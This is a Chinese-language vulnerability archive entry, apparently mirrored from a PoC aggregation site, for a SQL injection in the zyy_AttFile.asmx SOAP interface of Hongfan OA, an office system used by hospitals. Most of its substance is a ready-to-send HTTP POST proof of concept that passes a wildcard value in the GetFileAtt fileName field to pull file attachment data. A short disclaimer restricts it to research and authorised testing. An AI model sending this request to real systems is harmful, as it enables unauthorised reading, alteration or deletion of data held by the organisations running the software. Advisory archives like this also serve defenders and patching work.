---
title: 红帆oa zyy_attfile.asmx sql注入
cve: ''
severity: 中危
type: SQL注入
vendor: 红帆
product: 红帆OA
published: '2023-07-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-4748.html
biupoc_url: https://poc.biu.life/ti/cUrAt9Lv46Lyjrfl-yVtYkVoMk5j6JKa8i1B7gJ_C-E3mpN5VQAiJKMRi5uZG0W7QFhm8XjbWVm8dlcs
references:
- https://www.ddpoc.com/DVB-2023-4748.html
---

# 红帆oa zyy_attfile.asmx sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cUrAt9Lv46Lyjrfl-yVtYkVoMk5j6JKa8i1B7gJ_C-E3mpN5VQAiJKMRi5uZG0W7QFhm8XjbWVm8dlcs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：红帆OA
- **收录日期**：2023-07-12
- **PoC 状态**：Public

## 描述

红帆科技深耕医疗行业21年,专注医疗行政办公管理,经过了多年的经验积累,oa办公系统、bpm,移动oa,流程管理等系统在实际应用中得到了良好的印证。红帆OA系统存在sql注入漏洞：获取数据、修改数据、删除数据等

## PoC

```http
POST /iOffice/prg/interface/zyy_AttFile.asmx HTTP/1.1
Host: 
Content-Type: text/xml
Content-Length: 388

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xmlns:xsd="http://www.w3.org/2001/XMLSchema"
    xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
    <soap:Body>
        <GetFileAtt
            xmlns="http://tempuri.org/">
            <fileName>%</fileName>
        </GetFileAtt>
    </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2023/2023_红帆oa-zyy-attfile-asmx-sql注入.http`](../../pocs/2023/2023_红帆oa-zyy-attfile-asmx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-4748.html
